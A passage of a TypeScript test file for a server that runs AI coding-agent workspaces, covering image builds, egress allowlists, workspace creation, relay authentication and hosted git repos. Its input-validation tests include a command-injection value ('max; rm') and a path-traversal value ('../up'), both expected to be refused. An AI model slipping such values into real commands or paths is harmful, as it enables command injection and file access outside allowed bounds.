      expect(await defaults()).toEqual(['yaac'])

      const cacheDays = project['cache-days']
      expect((await cacheDays.$put({ param: { projectId: DEMO }, json: { days: 7 } })).status).toBe(204)
      expect((await getProjectRow(DEMO))?.imageCacheDays).toBe(7)
      expect((await cacheDays.$put({ param: { projectId: DEMO }, json: { days: 0 } })).status).toBe(400)
      expect((await cacheDays.$put({ param: { projectId: DEMO }, json: { days: null } })).status).toBe(204)
      expect((await getProjectRow(DEMO))?.imageCacheDays).toBeUndefined()
    })

    it('keeps one user image per user, which must layer on the project\'s image, and shows it to no one else', async () => {
      vi.stubEnv('YAAC_ALLOWED_HOSTS', 'srv.tailnet.ts.net')
      const app = buildApp({ buildId: 'test', access: () => 'tailnet' })
      const as = (login: string): RequestInit => ({ headers: asTailnet(login, 'srv.tailnet.ts.net') })
      const userImage = async (login: string): Promise<unknown> => (await app.request('/api/image/user', as(login))).json()
      const put = (login: string, body: unknown): Response | Promise<Response> =>
        app.request('/api/image/user', rawInit({ ...as(login), method: 'PUT', body: JSON.stringify(body) }))

      expect(await userImage('alice@example.com')).toEqual({ image: null })
      expect((await put('alice@example.com', { dockerfile: 'FROM ubuntu:24.04\n' })).status).toBe(400)
      const file = await (await app.request('/api/image/user/files', rawInit({
        ...as('alice@example.com'), method: 'POST', body: JSON.stringify({ content: '[user]\n' }),
      }))).json() as { sha256: string; size: number }
      const saved = await put('alice@example.com', { dockerfile: LAYERED, files: { gitconfig: file } })
      expect(saved.status).toBe(200)
      expect(await saved.json()).toMatchObject({ changed: true, revision: { number: 1, files: { gitconfig: file } } })
      // Alice owns no project, so there is no image for it to top yet.
      expect(builds).toEqual([])

      const { image } = await userImage('alice@example.com') as { image: ImageSummary }
      expect(image).toMatchObject({ name: 'Dockerfile.user', scope: 'user', currentRevision: { number: 1 }, state: 'never-built' })
      expect(await userImage('bob@example.com')).toEqual({ image: null })
      expect((await app.request(`/api/image/${image.id}`, as('bob@example.com'))).status).toBe(403)
      vi.unstubAllEnvs()
    })

    it('lists, reads, cancels and retries a project\'s builds, and allows a host a build was refused', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const created = await client.image.project[':projectId'].$post({ param: { projectId: DEMO }, json: { name: 'web', dockerfile: 'FROM ubuntu\n' } })
      const { id } = await created.json()
      await nextBuild()
      const running = await newestBuild(client, id, 'running')
      expect(await (await client.image.builds.$get({ query: { projectId: DEMO } })).json()).toEqual([
        expect.objectContaining({ id: running.id, imageName: 'web', layer: 'project', reason: 'save', stepCurrent: 1, stepText: 'RUN echo hi' }),
      ])
      const build = client.image.builds[':buildId']
      expect(await (await build.$get({ param: { buildId: running.id } })).json()).toMatchObject({ id: running.id, status: 'running' })

      // The log is read on from where the last read ended.
      const log = (offset: number) => build.log.$get({ param: { buildId: running.id }, query: { offset: String(offset) } })
      const first = await (await log(0)).json()
      expect(first).toEqual({ text: '#5 [1/1] RUN echo hi\n', offset: 21, done: false })
      expect(await (await log(first.offset)).json()).toEqual({ text: '', offset: 21, done: false })

      expect((await build.cancel.$post({ param: { buildId: running.id } })).status).toBe(204)
      await newestBuild(client, id, 'cancelled')
      expect((await build.cancel.$post({ param: { buildId: running.id } })).status).toBe(409)
      expect(await (await log(first.offset)).json()).toEqual({ text: '', offset: 21, done: true })

      // A retry builds the same revision again; this one is refused a host.
      const retried = await build.retry.$post({ param: { buildId: running.id }, json: {} })
      expect(retried.status).toBe(202)
      expect(await retried.json()).toEqual([expect.objectContaining({ reason: 'manual', revisionNumber: 1, layer: 'project' })])
      ;(await nextBuild()).settle({ ok: false, error: 'pull refused', failedLayer: 'project', blockedHosts: ['registry.example.com'] })
      const failed = await newestBuild(client, id, 'failed')
      expect(failed).toMatchObject({ error: 'pull refused', blockedHosts: ['registry.example.com'] })

      // Allowing it lets the project reach it, and builds again.
      const allowed = await build['allow-host'].$post({ param: { buildId: failed.id }, json: { host: 'registry.example.com' } })
      expect(allowed.status).toBe(202)
      expect(await allowed.json()).toEqual({
        allowed: ['registry.example.com'], builds: [expect.objectContaining({ reason: 'manual', revisionNumber: 1 })],
      })
      expect((await getProjectRow(DEMO))?.egressAllowlist.hosts).toContain('registry.example.com')
      const again = await nextBuild()
      expect(again.request.allowedHosts).toContain('registry.example.com')
      again.settle({ ok: true, blockedHosts: [] })
      await newestBuild(client, id, 'succeeded')

      // A build asked for by hand, importing no cache.
      const manual = await client.image[':imageId'].builds.$post({ param: { imageId: id }, json: { noCache: true } })
      expect(manual.status).toBe(202)
      expect(await manual.json()).toEqual([expect.objectContaining({ reason: 'manual', noCache: true })])
      const fresh = await nextBuild()
      expect(fresh.request.noCache).toBe(true)
      fresh.settle({ ok: true, blockedHosts: [] })
      await newestBuild(client, id, 'succeeded')

      const all = await (await client.image.builds.$get({ query: { imageId: id } })).json()
      expect(all.map((b) => b.status)).toEqual(['succeeded', 'succeeded', 'failed', 'cancelled'])
      expect((await client.image.builds.$get({ query: {} })).status).toBe(400)
      expect((await build.$get({ param: { buildId: randomUUID() } })).status).toBe(404)
    })

    it('reads and sets the install\'s build concurrency', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const settings = client.image.settings
      expect(await (await settings.$get()).json()).toEqual({ buildConcurrency: 2 })
      expect(await (await settings.$put({ json: { buildConcurrency: 4 } })).json()).toEqual({ buildConcurrency: 4 })
      expect(await (await settings.$get()).json()).toEqual({ buildConcurrency: 4 })
      expect((await settings.$put({ json: { buildConcurrency: 17 } })).status).toBe(400)
      expect(await (await settings.$put({ json: { buildConcurrency: null } })).json()).toEqual({ buildConcurrency: 2 })
    })
  })

  describe('POST /workspace/create', () => {
    it('rejects missing project', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST',
        body: JSON.stringify({}),
      }))
      expect(res.status).toBe(400)
    })

    it('rejects an unknown tool with VALIDATION', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST',
        body: JSON.stringify({ project: DEMO, tool: 'mystery' }),
      }))
      expect(res.status).toBe(400)
      const body = await res.json() as { error: { code: string } }
      expect(body.error.code).toBe('VALIDATION')
    })

    // A create sets the project's next defaults: the agent, plus the fields
    // the request named, stored per agent. Omitted fields keep their
    // previous values.
    it('remembers the agent and what the request named for it', async () => {
      mockCreateWorkspace.mockResolvedValue({
        workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [],
      })
      const app = buildApp({ buildId: 'test' })
      const create = async (body: Record<string, unknown>): Promise<void> => {
        const res = await app.request('/api/workspace/create', rawInit({
          method: 'POST', body: JSON.stringify({ project: DEMO, ...body }),
        }))
        await res.text() // drain the NDJSON stream so the handler finishes
      }

      await create({
        tool: 'claude', model: 'claude-sonnet-5', permissionMode: 'plan', mode: 'acp', effort: 'max',
        agentOptions: { idleCompaction: true },
      })
      await create({ tool: 'pi', permissionMode: 'bypass' })
      expect(await getProjectRow(DEMO)).toMatchObject({
        lastTool: 'pi',
        createDefaults: {
          claude: {
            model: 'claude-sonnet-5', permissionMode: 'plan', mode: 'acp', efforts: { 'claude-sonnet-5': 'max' }, agentOptions: { idleCompaction: true },
          },
          pi: { permissionMode: 'bypass' },
        },
      })

      // A bare create reuses the agent's remembered settings, mode included;
      // with no mode remembered, it is chat.
      await create({ tool: 'claude' })
      expect(mockCreateWorkspace.mock.calls.at(-1)?.[1]).toMatchObject({
        session: {
          tool: 'claude', model: 'claude-sonnet-5', permissionMode: 'plan', mode: 'acp', effort: 'max', agentOptions: { idleCompaction: true },
        },
      })
      await create({ tool: 'pi' })
      expect(mockCreateWorkspace.mock.calls.at(-1)?.[1]).toMatchObject({ session: { tool: 'pi', mode: 'acp' } })
      // ...and records only the agent.
      expect((await getProjectRow(DEMO))?.createDefaults.claude).toEqual({
        model: 'claude-sonnet-5', permissionMode: 'plan', mode: 'acp', efforts: { 'claude-sonnet-5': 'max' }, agentOptions: { idleCompaction: true },
      })

      // An effort is one lowercase word, since it is embedded bare in the
      // launch command.
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST', body: JSON.stringify({ project: DEMO, tool: 'claude', effort: 'max; rm' }),
      }))
      expect(res.status).toBe(400)
      expect((await getProjectRow(DEMO))?.createDefaults.pi).toEqual({ permissionMode: 'bypass', efforts: {}, agentOptions: {} })
    })

    // And the session the webapp minted the id of, which the create opens.
    it('names the launch model and the session on the provisioning row', async () => {
      let rowModel: unknown
      mockCreateWorkspace.mockImplementation((_projectId, opts) => {
        rowModel = listProvisioning().find((p) => p.workspaceId === opts.workspaceId)
        return Promise.resolve({ workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [] })
      })
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST', body: JSON.stringify({ project: DEMO, tool: 'claude', model: 'claude-opus-5-5', sessionId: SESSION }),
      }))
      await res.text()
      expect(rowModel).toMatchObject({ model: 'claude-opus-5-5', modelName: 'Opus 5.5', sessionId: SESSION })
      expect(mockCreateWorkspace.mock.calls.at(-1)?.[1]).toMatchObject({ session: { id: SESSION } })
    })

    it('streams progress and a terminal result event from createWorkspace', async () => {
      mockCreateWorkspace.mockImplementation((_projectId, opts) => {
        opts.onProgress?.('Fetching latest from remote...')
        opts.onProgress?.('Creating workspace job yaac-demo-sess-x...')
        return Promise.resolve({ workspaceId: 'sess-x', jobName: 'yaac-demo-sess-x', forwardedPorts: [], sessionId: SESSION })
      })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.create.$post({
        json: {
          project: DEMO,
        },
      })
      expect(res.status).toBe(200)
      expect(res.headers.get('content-type')).toBe('application/x-ndjson')
      const text = await res.text()
      const events = text.trim().split('\n').map((line) => JSON.parse(line) as unknown)
      expect(events).toEqual([
        { type: 'progress', message: 'Fetching latest from remote...' },
        { type: 'progress', message: 'Creating workspace job yaac-demo-sess-x...' },
        // The CLI attaches to the session the create opened.
        { type: 'result', result: { workspaceId: 'sess-x', jobName: 'yaac-demo-sess-x', forwardedPorts: [], sessionId: SESSION } },
      ])
    })

    it('emits a terminal error event when createWorkspace throws', async () => {
      mockCreateWorkspace.mockRejectedValue(new ServerError('VALIDATION', 'no github token'))
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.create.$post({ json: { project: DEMO } })
      expect(res.status).toBe(200)
      const events = (await res.text()).trim().split('\n').map((l) => JSON.parse(l) as unknown)
      expect(events).toEqual([
        { type: 'error', error: { code: 'VALIDATION', message: 'no github token' } },
      ])
    })

    it('threads a branch and an image into createWorkspace', async () => {
      mockCreateWorkspace.mockResolvedValue({
        workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [],
      })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.create.$post({
        json: { project: DEMO, branch: 'dev', imageId: STOCK_IMAGE_ID, awaitBuild: true },
      })
      expect(res.status).toBe(200)
      await res.text()
      expect(mockCreateWorkspace).toHaveBeenCalledWith(DEMO, expect.objectContaining({
        start: expect.objectContaining({ repos: [expect.objectContaining({ path: '', branch: 'dev' })], cwd: '' }) as unknown,
        imageId: STOCK_IMAGE_ID,
        awaitBuild: true,
      }))
      const bad = await client.workspace.create.$post({ json: { project: DEMO, imageId: 'stock' } })
      expect(bad.status).toBe(400)
    })

    // What the CLI sends as typed: a name, an id or an id prefix.
    it('resolves the project a create names, and refuses an ambiguous or unknown one', async () => {
      mockCreateWorkspace.mockResolvedValue({
        workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [],
      })
      const app = buildApp({ buildId: 'test' })
      const create = async (project: string): Promise<{ status: number; text: string }> => {
        const res = await app.request('/api/workspace/create', rawInit({
          method: 'POST', body: JSON.stringify({ project }),
        }))
        return { status: res.status, text: await res.text() }
      }
      for (const ref of ['demo', DEMO, DEMO.slice(0, 8)]) {
        expect((await create(ref)).status, ref).toBe(200)
        expect(mockCreateWorkspace.mock.calls.at(-1)?.[0]).toBe(DEMO)
      }
      expect((await create('nope')).status).toBe(404)

      // Adding the same remote twice gives two projects with one name.
      const twin = '0b0b0b0b-0000-4000-8000-000000000002'
      await writeProject(twin)
      const ambiguous = await create('demo')
      expect(ambiguous.status).toBe(400)
      expect(ambiguous.text).toContain(twin)
      expect(mockCreateWorkspace).toHaveBeenCalledTimes(3)
    })

    it('rejects an empty branch with VALIDATION', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST',
        body: JSON.stringify({ project: DEMO, branch: '' }),
      }))
      expect(res.status).toBe(400)
    })

    it('threads a client-supplied workspaceId into createWorkspace', async () => {
      mockCreateWorkspace.mockResolvedValue({
        workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [],
      })
      const id = '11111111-1111-4111-8111-111111111111'
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.create.$post({ json: { project: DEMO, workspaceId: id } })
      expect(res.status).toBe(200)
      await res.text()
      expect(mockCreateWorkspace).toHaveBeenCalledWith(DEMO, expect.objectContaining({ workspaceId: id }))
    })

    // Reusing a live id would overwrite its row, and a failed create would
    // then tear down the live workspace as if it were its own.
    it('answers 409 for an id a workspace already holds, touching nothing', async () => {
      const id = '22222222-2222-4222-8222-222222222222'
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: id, repos: [{ repoId: DEMO, path: '', baseBranch: 'main' }] })
      const before = (await getProjectWorkspaceRows(DEMO)).get(id)
      await writeProject(WEB, 'https://github.com/acme/web', 'web')
      const app = buildApp({ buildId: 'test' })

      for (const project of [DEMO, WEB]) {
        const res = await app.request('/api/workspace/create', rawInit({
          method: 'POST', body: JSON.stringify({ project, workspaceId: id }),
        }))
        expect(res.status, project).toBe(409)
      }

      expect(mockCreateWorkspace).not.toHaveBeenCalled()
      expect(listProvisioning()).toEqual([])
      expect((await getProjectWorkspaceRows(DEMO)).get(id)).toEqual(before)
    })

    // Still provisioning: no row yet, but the id is taken all the same.
    it('answers 409 for an id a create is still provisioning, leaving its row alone', async () => {
      const id = '33333333-3333-4333-8333-333333333333'
      registerProvisioning({ workspaceId: id, projectId: DEMO, tool: 'claude', kind: 'create' })
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST', body: JSON.stringify({ project: DEMO, workspaceId: id }),
      }))
      expect(res.status).toBe(409)
      expect(mockCreateWorkspace).not.toHaveBeenCalled()
      expect(listProvisioning()).toEqual([expect.objectContaining({ workspaceId: id, message: 'Starting…' })])
      expect(listProvisioning()[0].error).toBeUndefined()
    })

    // A workspace with no session runs no agent, so nothing a session would
    // take may come with it, and no agent's defaults are remembered.
    it('starts a workspace with no session, refusing a prompt or agent setting beside it', async () => {
      mockCreateWorkspace.mockResolvedValue({ workspaceId: 'sess-x', jobName: 'j', forwardedPorts: [] })
      const app = buildApp({ buildId: 'test' })
      const create = (body: Record<string, unknown>): Promise<Response> => Promise.resolve(app.request('/api/workspace/create', rawInit({
        method: 'POST', body: JSON.stringify({ project: DEMO, noSession: true, ...body }),
      })))

      const res = await create({ title: 'Scratch' })
      expect(res.status).toBe(200)
      await res.text()
      expect(mockCreateWorkspace.mock.calls[0][1]).toMatchObject({ title: 'Scratch' })
      expect(mockCreateWorkspace.mock.calls[0][1]).not.toHaveProperty('session')
      expect((await getProjectRow(DEMO))?.lastTool).toBeUndefined()

      for (const extra of [{ prompt: 'go' }, { tool: 'claude' }, { permissionMode: 'plan' }, { mode: 'acp' }]) {
        const refused = await create(extra)
        expect(refused.status, JSON.stringify(extra)).toBe(400)
        expect((await refused.json() as { error: unknown }).error).toEqual({
          code: 'VALIDATION', message: 'a workspace with no agent takes no prompt or agent settings',
        })
      }
      expect(mockCreateWorkspace).toHaveBeenCalledTimes(1)
    })

    it('rejects a non-uuid workspaceId with VALIDATION', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/create', rawInit({
        method: 'POST',
        body: JSON.stringify({ project: DEMO, workspaceId: 'not-a-uuid' }),
      }))
      expect(res.status).toBe(400)
      const body = await res.json() as { error: { code: string } }
      expect(body.error.code).toBe('VALIDATION')
    })
  })

  describe('POST /workspace/provisioning/:id/dismiss', () => {
    it('removes a failed registry entry and returns 204', async () => {
      registerProvisioning({ workspaceId: 'dz-1', projectId: DEMO, tool: 'claude', kind: 'create' })
      failProvisioning('dz-1', 'failed')
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.provisioning[':id'].dismiss.$post({ param: { id: 'dz-1' } })
      expect(res.status).toBe(204)
      expect(listProvisioning().some((p) => p.workspaceId === 'dz-1')).toBe(false)
    })

    it('is idempotent for an unknown id', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.provisioning[':id'].dismiss.$post({ param: { id: 'nope' } })
      expect(res.status).toBe(204)
    })
  })

  describe('POST /workspace/restart', () => {
    it('rejects missing workspaceId', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/restart', rawInit({
        method: 'POST',
        body: JSON.stringify({}),
      }))
      expect(res.status).toBe(400)
    })

    it('answers 404, before any stream, for an id no workspace has', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/restart', rawInit({
        method: 'POST', body: JSON.stringify({ workspaceId: 'nope' }),
      }))
      expect(res.status).toBe(404)
      expect(mockCreateWorkspace).not.toHaveBeenCalled()
    })

    it('streams progress and a result event from the relaunch, by the resolved id', async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-x' })
      mockCreateWorkspace.mockImplementation((_projectId, opts) => {
        opts.onProgress?.('Reusing existing workspace at /wt/sess-x')
        return Promise.resolve({ workspaceId: 'sess-x', jobName: 'yaac-demo-sess-x', forwardedPorts: [] })
      })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      // The CLI sends a prefix as typed; the route resolves the full id.
      const res = await client.workspace.restart.$post({
        json: {
          workspaceId: 'sess',
        },
      })
      expect(res.status).toBe(200)
      expect(res.headers.get('content-type')).toBe('application/x-ndjson')
      const events = (await res.text()).trim().split('\n').map((line) => JSON.parse(line) as unknown)
      expect(events).toEqual([
        { type: 'progress', message: 'Reusing existing workspace at /wt/sess-x' },
        { type: 'result', result: { workspaceId: 'sess-x', jobName: 'yaac-demo-sess-x', forwardedPorts: [] } },
      ])
      // It brings back the sessions the workspace had open.
      expect(mockCreateWorkspace).toHaveBeenCalledWith(DEMO, expect.objectContaining({ workspaceId: 'sess-x', resume: true }))
    })

    it('emits a terminal error event when the relaunch throws', async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-y' })
      mockCreateWorkspace.mockRejectedValue(new ServerError('INTERNAL', 'image pull failed'))
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.restart.$post({ json: { workspaceId: 'sess-y' } })
      expect(res.status).toBe(200)
      const events = (await res.text()).trim().split('\n').map((l) => JSON.parse(l) as unknown)
      expect(events).toEqual([
        { type: 'error', error: { code: 'INTERNAL', message: 'image pull failed' } },
      ])
    })

    it('answers 409 for a workspace already provisioning', async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-z' })
      registerProvisioning({ workspaceId: 'sess-z', projectId: DEMO, tool: 'claude', kind: 'restart' })
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/restart', rawInit({
        method: 'POST', body: JSON.stringify({ workspaceId: 'sess-z' }),
      }))
      expect(res.status).toBe(409)
      expect(mockCreateWorkspace).not.toHaveBeenCalled()
    })
  })

  describe('POST /workspace/stop', () => {
    it('rejects a missing workspaceId', async () => {
      const app = buildApp({ buildId: 'test' })
      const res = await app.request('/api/workspace/stop', rawInit({
        method: 'POST',
        body: JSON.stringify({}),
      }))
      expect(res.status).toBe(400)
    })

    it('delegates to stopWorkspace and returns the result', async () => {
      mockDeleteSession.mockResolvedValue({
        workspaceId: 'sess-x',
        projectId: DEMO,
      })
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const res = await client.workspace.stop.$post({ json: { workspaceId: 'sess-x' } })
      expect(res.status).toBe(200)
      expect(mockDeleteSession).toHaveBeenCalledWith(local, 'sess-x')
    })
  })

  describe('POST /workspace/mama on the relay listener', () => {
    // What the egress proxy sends for a k8s workspace pod: its own secret,
    // and the caller it resolved from the pod's source IP.
    const relay = async (bearer: string, workspaceId: string, body: string): Promise<Response> =>
      await buildMamaRelayApp((b) => Promise.resolve(b === 'proxy-secret'), { buildId: 'test' }).request('/api/workspace/mama', {
        method: 'POST',
        headers: {
          'authorization': `Bearer ${bearer}`,
          'x-yaac-workspace-id': workspaceId,
          'content-type': 'application/json',
        },
        body,
      })

    it('runs the command for the workspace the proxy names', async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-a' })
      const res = await relay('proxy-secret', 'sess-a', JSON.stringify({ command: 'rename', body: 'Relayed' }))
      expect(res.status).toBe(200)
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-a')?.title).toBe('Relayed')

      // A refusal comes back as 422, like the containerless route's.
      const refused = await relay('proxy-secret', 'sess-a', JSON.stringify({ command: 'delete' }))
      expect(refused.status).toBe(422)
    })

    it('refuses a caller that is not the proxy, or a workspace that does not exist', async () => {
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-a' })
      const body = JSON.stringify({ command: 'rename', body: 'Forged' })
      expect((await relay('guess', 'sess-a', body)).status).toBe(401)
      expect((await relay('proxy-secret', 'sess-gone', body)).status).toBe(401)
      expect((await getProjectWorkspaceRows(DEMO)).get('sess-a')?.title).not.toBe('Forged')
    })
  })

  // A repo whose remote the server hosts (docs/hosted-projects.md): made
  // with its project through the route, read by a workspace through the
  // relay listener exactly as the egress proxy sends it, and guarded by a
  // setting.
  describe('hosted repos', () => {
    const relayGit = async (repoId: string, workspaceId: string, bearer = 'proxy-secret'): Promise<Response> =>
      await buildMamaRelayApp((b) => Promise.resolve(b === 'proxy-secret'), { buildId: 'test' })
        .request(`/api/workspace/git/${repoId}.git/info/refs?service=git-upload-pack`, {
          headers: { 'authorization': `Bearer ${bearer}`, 'x-yaac-workspace-id': workspaceId },
        })

    /** A project made with one hosted repo, and that repo's id. */
    const hostedProject = async (name: string): Promise<{ projectId: string; repoId: string }> => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const created = await client.project.create.$post({ json: { name } })
      expect(created.status).toBe(200)
      const project = await created.json()
      expect(project.name).toBe(name.toLowerCase())
      const [link] = (await getProjectRow(project.id))?.repos ?? []
      expect(link).toMatchObject({ dir: project.name, repo: { hosted: true, guardDefaultBranch: true } })
      return { projectId: project.id, repoId: link.repo.id }
    }

    it('creates one, and serves its remote to the workspaces of the projects that link it only', async () => {
      const { projectId, repoId } = await hostedProject('Fresh')

      await recordWorkspaceCreated({ projectId, workspaceId: 'sess-h' })
      await recordWorkspaceCreated({ projectId: DEMO, workspaceId: 'sess-other' })
      const own = await relayGit(repoId, 'sess-h')
      expect(own.status).toBe(200)
      expect(own.headers.get('content-type')).toBe('application/x-git-upload-pack-advertisement')
      expect(await own.text()).toContain('# service=git-upload-pack')
      expect((await relayGit(repoId, 'sess-other')).status).toBe(403)
      expect((await relayGit(repoId, 'sess-h', 'guess')).status).toBe(401)
    })

    it('shares one with another user, whose workspaces reach it from a project of theirs until the share ends', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const { repoId } = await hostedProject('together')
      const bob = await seeTailnetUser('bob@example.com', 'Bob')
      await recordTestProject(WEB, { repo: false, owner: bob })
      await linkProjectRepo(WEB, repoId, 'together')
      await recordWorkspaceCreated({ projectId: WEB, workspaceId: 'sess-s' })
      expect((await relayGit(repoId, 'sess-s')).status).toBe(403)

      const shared = await client.repo[':repoId'].share.$post({ param: { repoId }, json: { userId: bob } })
      expect(shared.status).toBe(204)
      expect((await (await client.repo.list.$get()).json()).find((r) => r.id === repoId)).toMatchObject({
        hosted: true, sharedWith: [bob], projects: [{ id: WEB, owner: bob }, { name: 'together', owner: BUILT_IN_USER_ID }],
      })
      expect((await relayGit(repoId, 'sess-s')).status).toBe(200)

      const unshare = client.repo[':repoId'].unshare
      expect((await unshare.$post({ param: { repoId }, json: { userId: bob } })).status).toBe(204)
      expect((await relayGit(repoId, 'sess-s')).status).toBe(403)
      expect((await unshare.$post({ param: { repoId }, json: { userId: bob } })).status).toBe(404)
    })

    it('turns the default-branch guard off and on, for a hosted repo only', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const { repoId } = await hostedProject('guarded')
      const guard = client.repo[':repoId']['default-branch-guard']

      expect((await guard.$put({ param: { repoId }, json: { enabled: false } })).status).toBe(204)
      expect((await getRepo(repoId))?.guardDefaultBranch).toBe(false)
      expect((await guard.$put({ param: { repoId: DEMO }, json: { enabled: false } })).status).toBe(400)
    })

    it('sets the default branch to one the repository has, for a hosted repo only', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const { repoId } = await hostedProject('retarget')
      const branch = client.repo[':repoId']['default-branch']

      // An empty repository has no branch to name.
      const refused = await branch.$put({ param: { repoId }, json: { branch: 'main' } })
      expect(refused.status).toBe(400)
      expect(((await refused.json()) as { error: { message: string } }).error.message).toMatch(/has no branch "main"/)
      expect((await branch.$put({ param: { repoId: DEMO }, json: { branch: 'main' } })).status).toBe(400)
    })

    // Deleting is the one way a repo goes: the delete says what it would
    // reach, then unlinks it everywhere and removes it.
    it('previews and deletes one, unlinking it from the project made with it', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const { projectId, repoId } = await hostedProject('doomed')
      const preview = await client.repo[':repoId']['delete-preview'].$get({ param: { repoId } })
      expect(await preview.json()).toEqual({
        hosted: true, projects: [{ id: projectId, name: 'doomed', owner: BUILT_IN_USER_ID }], heldBy: [],
      })

      const deleted = await client.repo[':repoId'].$delete({ param: { repoId } })
      expect(deleted.status).toBe(200)
      expect(await deleted.json()).toEqual({ heldBy: [] })
      expect(await getRepo(repoId)).toBeUndefined()
      expect((await getProjectRow(projectId))?.repos).toEqual([])
      expect((await client.repo[':repoId'].$delete({ param: { repoId } })).status).toBe(404)
    })
  })

  // Which repos a project links (docs/project-repos.md).
  describe('project repo routes', () => {
    it('links a new hosted repo and an existing one, renames and reorders the links, and unlinks without deleting', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const links = async (): Promise<string[]> => ((await getProjectRow(DEMO))?.repos ?? []).map((l) => l.dir)
      const repo = client.project[':projectId'].repo

      const added = await repo.$post({ param: { projectId: DEMO }, json: { hosted: true, dir: 'notes' } })
      expect(added.status).toBe(200)
      const { repoId } = await added.json()
      expect(await getRepo(repoId)).toMatchObject({ hosted: true, owner: BUILT_IN_USER_ID })
      expect(await links()).toEqual(['demo', 'notes'])
      // A folder is one path segment, unique in the project; a repo links once.
      expect((await repo.$post({ param: { projectId: DEMO }, json: { hosted: true, dir: 'notes' } })).status).toBe(409)
      expect((await repo.$post({ param: { projectId: DEMO }, json: { hosted: true, dir: 'a/b' } })).status).toBe(400)
      expect((await repo.$post({ param: { projectId: DEMO }, json: { repoId } })).status).toBe(409)

      const link = repo[':repo']
      expect((await link.$patch({ param: { projectId: DEMO, repo: 'notes' }, json: { dir: 'docs' } })).status).toBe(204)
      expect((await client.project[':projectId']['repo-order'].$put({ param: { projectId: DEMO }, json: { repos: ['docs', 'demo'] } })).status).toBe(204)
      expect(await links()).toEqual(['docs', 'demo'])
      expect((await link.$patch({ param: { projectId: DEMO, repo: 'nope' }, json: { dir: 'x' } })).status).toBe(404)

      expect((await link.$delete({ param: { projectId: DEMO, repo: 'docs' } })).status).toBe(204)
      expect(await links()).toEqual(['demo'])
      expect(await getRepo(repoId)).toBeDefined()
      // Linked again by id, since it is still its owner's.
      expect((await repo.$post({ param: { projectId: DEMO }, json: { repoId } })).status).toBe(200)
      expect(await links()).toEqual(['demo', 'demo-2'])
    })
  })

  describe('project settings routes', () => {
    it('replaces the gitignored paths a stop keeps, refusing one outside the checkout', async () => {
      const client = makeTestApiClient(buildApp({ buildId: 'test' }))
      const kept = client.project[':projectId']['kept-ignored-paths']

      const res = await kept.$put({ param: { projectId: DEMO }, json: { paths: ['.env', 'target/release/'] } })
      expect(res.status).toBe(200)
      expect(await res.json()).toEqual({ paths: ['.env', 'target/release'] })
      expect((await getProjectRow(DEMO))?.keptIgnoredPaths).toEqual(['.env', 'target/release'])
      expect((await kept.$put({ param: { projectId: DEMO }, json: { paths: ['../up'] } })).status).toBe(400)
      expect((await getProjectRow(DEMO))?.keptIgnoredPaths).toEqual(['.env', 'target/release'])
    })

    it('stores an uploaded icon and serves it back, cached only under its own hash, refusing a non-image and an oversized body, then removes it', async () => {
      const app = buildApp({ buildId: 'test' })
      const client = makeTestApiClient(app)
      const icon = client.project[':projectId'].icon
      const put = (body: Uint8Array<ArrayBuffer>) => icon.$put({ param: { projectId: DEMO } }, { init: { body, headers: { 'Content-Type': 'image/png' } } })
      const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 7])

      expect((await put(png)).status).toBe(204)
      const served = await icon.$get({ param: { projectId: DEMO } })
      expect(served.status).toBe(200)
      expect(served.headers.get('content-type')).toBe('image/png')
      expect(served.headers.get('x-content-type-options')).toBe('nosniff')
      expect(new Uint8Array(await served.arrayBuffer())).toEqual(png)
      // The browser keeps it only under the hash the snapshot names for it.
      const hash = (await (await client.project.list.$get()).json()).find((p) => p.id === DEMO)?.iconHash
      const cacheFor = async (v: string): Promise<string | null> =>
